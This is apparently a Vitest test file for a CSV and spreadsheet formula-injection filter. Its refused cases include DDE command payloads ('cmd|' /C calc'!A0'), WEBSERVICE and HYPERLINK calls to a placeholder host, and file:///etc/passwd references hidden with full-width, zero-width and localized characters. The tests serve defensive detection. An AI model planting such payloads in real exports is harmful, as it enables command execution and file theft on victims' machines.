import { describe, expect, it } from "vitest";
import {
  csvCellIsSafe,
  csvRefusal,
  formulaVerdict,
  functionIsAllowed,
  riskyCsv,
  riskyCsvCell,
} from "../safe-formula";

const names = {
  sheets: ["Data", "Summary", "Q1 2026", "O'Brien"],
  names: ["Rate", "Sales"],
};

describe("the safe-formula rule (HX16)", () => {
  it.each([
    "SUM(A1:A10)",
    "=SUM(Data!B2:B60001)",
    'ROUND(SUMIFS(Data!$C:$C,Data!$A:$A,">=2026-01-01"),2)',
    "'Q1 2026'!A1*Rate",
    "'O''Brien'!B2+1",
    "IFERROR(VLOOKUP(A2,Data!A:D,4,FALSE),0)",
    "_xlfn.XLOOKUP(A2,Data!A:A,Data!B:B)",
    "_xlfn._xlws.FILTER(Data!A2:B9,Data!B2:B9>0)",
    "AVERAGE(1:1)",
    'A1&" | "&B1',
    'TEXTJOIN("|",TRUE,A1:A3)',
    "Sales[[#This Row],[Amount]]*1.18",
    "-A1%+.5e2^2",
    "LOG10(B4)",
    'IF(A1<>"",TRUE,#N/A)',
  ])("proves %s safe", (formula) => {
    expect(formulaVerdict(formula, names)).toEqual({ safe: true });
  });

  it.each([
    ['WEBSERVICE("https://x.example/"&A1)', "function_not_allowed"],
    ['HYPERLINK("https://x.example","click")', "function_not_allowed"],
    ["INDIRECT(\"'[book.xlsx]Sheet1'!A1\")", "function_not_allowed"],
    ['IMAGE("https://x.example/a.png")', "function_not_allowed"],
    ["cmd|' /C calc'!A0", "dde"],
    ["[1]Sheet1!A1", "external_reference"],
    ["'[Other.xlsx]Data'!A1", "external_reference"],
    ["'C:\\files\\Data'!A1", "external_reference"],
    ["Missing!A1", "unknown_sheet"],
    ["Nowhere*2", "unknown_name"],
    ["SUM(#REF!)", "broken_reference"],
    ["SUM(A1", "unparsed"],
    ['"unterminated', "unparsed"],
  ])("refuses %s as %s", (formula, why) => {
    const verdict = formulaVerdict(formula, names);
    expect(verdict.safe).toBe(false);
    expect(!verdict.safe && verdict.why).toBe(why);
  });

  it("refuses a formula past its length", () => {
    expect(formulaVerdict(`SUM(${"A1,".repeat(3000)}A1)`, names)).toMatchObject(
      {
        safe: false,
        why: "too_long",
      }
    );
  });

  it("knows a newer function by its file prefix, and nothing that only looks like one", () => {
    expect(functionIsAllowed("_xlfn.STDEV.S")).toBe(true);
    expect(functionIsAllowed("_xlfn.WEBSERVICE")).toBe(false);
    expect(functionIsAllowed("CALL")).toBe(false);
  });
});

describe("a CSV cell a spreadsheet would run", () => {
  it.each([
    "=1+1",
    "@SUM(A1)",
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|'x'!A0",
    "\tx",
    '=HYPERLINK("x")',
  ])("is refused: %s", (cell) => {
    expect(csvCellIsSafe(cell)).toBe(false);
  });

  it.each([
    "",
    "plain",
    "-12.50",
    "+3",
    "1,234.5",
    "45%",
    "+44 20 7946 0958",
    "-",
    "a=b",
  ])("is fine: %s", (cell) => {
    expect(csvCellIsSafe(cell)).toBe(true);
  });

  it("names the first such cell by its row and column, quotes and all", () => {
    const csv =
      'date,amount,note\r\n2026-01-02,-12.50,"Coffee, ""large"""\n2026-01-03,4,"=HYPERLINK(""x"")"\n';
    expect(riskyCsvCell(csv)).toEqual({ row: 3, column: 3 });
    expect(riskyCsvCell("a,b\n1,2\n")).toBeUndefined();
  });

  it("reads a CSV as a spreadsheet in any locale would, by comma, semicolon or bar (finding 112)", () => {
    expect(riskyCsv("name;link\nBob;=1+1\n", "csv")).toEqual({
      row: 2,
      column: 2,
    });
    expect(riskyCsv("name|link\nBob|=1+1\n", "csv")).toEqual({
      row: 2,
      column: 2,
    });
    expect(riskyCsv("name,amount\nAcme,=1+1\n", "csv")).toEqual({
      row: 2,
      column: 2,
    });
    expect(riskyCsv("name\tlink\nBob\t=1+1\n", "tsv")).toEqual({
      row: 2,
      column: 2,
    });
    expect(riskyCsv("name;amount\nAcme;12.50\n", "csv")).toBeUndefined();
  });
});

describe("a CSV cell read by semicolon or bar (S1, decision B2S1)", () => {
  it.each([
    '＝HYPERLINK("x")',
    "＠SUM(1)",
    "\n=1+1",
    '－1＋ＨＹＰＥＲＬＩＮＫ（"x"）',
  ])(
    "refuses a full-width or line-feed start under every reading: %s",
    (cell) => {
      expect(csvCellIsSafe(cell)).toBe(false);
      expect(csvCellIsSafe(cell, ";")).toBe(false);
    }
  );

  it.each([
    "-12.50,Groceries",
    "+61 400 000 000,Ann",
    "+61 400,Ann",
    "-5% vs plan",
    "+1 (555) 010-0199,Bob Smith,Lead",
    "- follow up next week",
    '-1,234.56,"ATM withdrawal","5,000.00"',
    '+44 20 7946 0958,Acme Ltd,"Met at expo',
    "-12,50;Lebensmittel",
  ])(
    "takes a signed cell with no call, pipe or outside reference as text: %s",
    (cell) => {
      expect(csvCellIsSafe(cell, ";")).toBe(true);
      expect(csvCellIsSafe(cell, "|")).toBe(true);
    }
  );

  it.each([
    '-1,5+HYPERLINK("x")',
    '-1,5+HYPERLINK ("x")',
    '-1,5+HYPERLINK\u200B("x")',
    '-1,5+HYPERLINK\u2800("x")',
    "-1,5+LOG10(1)",
    '-1,5+_xlfn.WEBSERVICE("x")',
    '-1,5+ГИПЕРССЫЛКА("x")',
    "-1,5+कार्य(1)",
    '-1,5＋ＨＹＰＥＲＬＩＮＫ（"x"）',
    "-1,5+cmd|' /C calc'!A0",
    "-1,5+'file:///etc/passwd'#$passwd.A1",
    "-1,5+'file:///etc/passwd' #$passwd.A1",
    "-1,5+\u2019file:///etc/passwd\u2019#$passwd.A1",
    "-1,5+＇file:///etc/passwd＇＃$passwd.A1",
    "-1,5+´file:///etc/passwd´#$passwd.A1",
    "-1,5+'C:\\R\\[Budget.xlsx]Annual'!C10",
    "-1,5+Budget.xlsx!Sales",
    "+1,5｜x！A0",
  ])(
    "refuses a signed cell that holds a call, a pipe or a reference outside: %s",
    (cell) => {
      expect(csvCellIsSafe(cell, ";")).toBe(false);
      expect(csvCellIsSafe(cell, "|")).toBe(false);
    }
  );

  it.each([
    "-250.00,Refund for invoice #1043",
    "+12,#launch week",
    "-5,see #3 and #4",
    "-1,5+A1#",
  ])(
    "takes a # that follows no quote as text: another document is only ever named in quotes before it (LibreOffice), and no other spreadsheet reaches a file with one: %s",
    (cell) => {
      expect(csvCellIsSafe(cell, ";")).toBe(true);
      expect(csvCellIsSafe(cell, "|")).toBe(true);
    }
  );

  it("keeps the comma reading as it was: a signed cell with any letter is refused", () => {
    expect(csvCellIsSafe("-12.50,Groceries")).toBe(false);
    expect(csvCellIsSafe("- follow up")).toBe(false);
    expect(csvCellIsSafe("- follow up", "\t")).toBe(false);
  });

  it("names the reading that refused a file, and what the cell holds", () => {
    expect(
      csvRefusal("amount,description\n-12.50,Coffee (large)\n", "csv")
    ).toEqual({
      row: 2,
      column: 1,
      reading: "semicolon",
      starts: "sign",
      holds: "call",
      wholeRow: true,
    });
    expect(csvRefusal("name,amount\nAcme,=1+1\n", "csv")).toEqual({
      row: 2,
      column: 2,
      reading: "comma",
      starts: "formula",
      holds: undefined,
      wholeRow: false,
    });
    expect(csvRefusal("a;b|+1'x'#y\n", "csv")).toMatchObject({
      reading: "bar",
      holds: "outside_reference",
    });
    expect(csvRefusal("name\tlink\nBob\t=1+1\n", "tsv")).toMatchObject({
      reading: "tab",
    });
    expect(
      csvRefusal("amount,description\n-12.50,Groceries\n", "csv")
    ).toBeUndefined();
  });
});
